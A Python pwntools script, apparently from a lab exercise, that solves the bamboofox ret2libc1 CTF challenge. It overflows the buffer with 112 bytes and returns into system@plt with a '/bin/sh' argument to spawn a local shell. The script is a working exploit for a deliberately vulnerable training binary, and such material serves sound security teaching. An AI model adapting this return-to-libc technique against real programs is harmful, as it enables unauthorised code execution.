#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-4 ret2libc1（bamboofox）
思路：开 NX。secure() 里有 system 调用（参数不是 /bin/sh），
     但 PLT 中存在 system@plt(0x8048460)，rodata 中有 "/bin/sh"(0x8048720)。
     IA-32 cdecl 通过栈传参：覆盖返回地址为 system@plt，
     其后依次布置 system 的“返回地址”(任意占位) 与参数 addr("/bin/sh")。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './ret2libc1'
io = process(BIN)

offset     = 112
system_plt = 0x8048460
binsh      = 0x8048720

io.recvuntil(b'RET2LIBC >_<\n')
payload = flat([
    b'A' * offset,
    system_plt,
    0xdeadbeef,      # system 返回地址占位
    binsh,           # system 的参数
])
io.sendline(payload)

io.sendline(b'echo RET2LIBC1_PWNED; id')
_out = io.recvuntil(b'groups', timeout=5)
try:
    _out += io.recv(timeout=0.5)
except Exception:
    pass
import sys as _s; _s.stdout.write(_out.decode('utf-8','replace')); _s.stdout.flush()
log.success('ret2libc1: shell obtained!')
io.sendline(b'exit')
io.wait()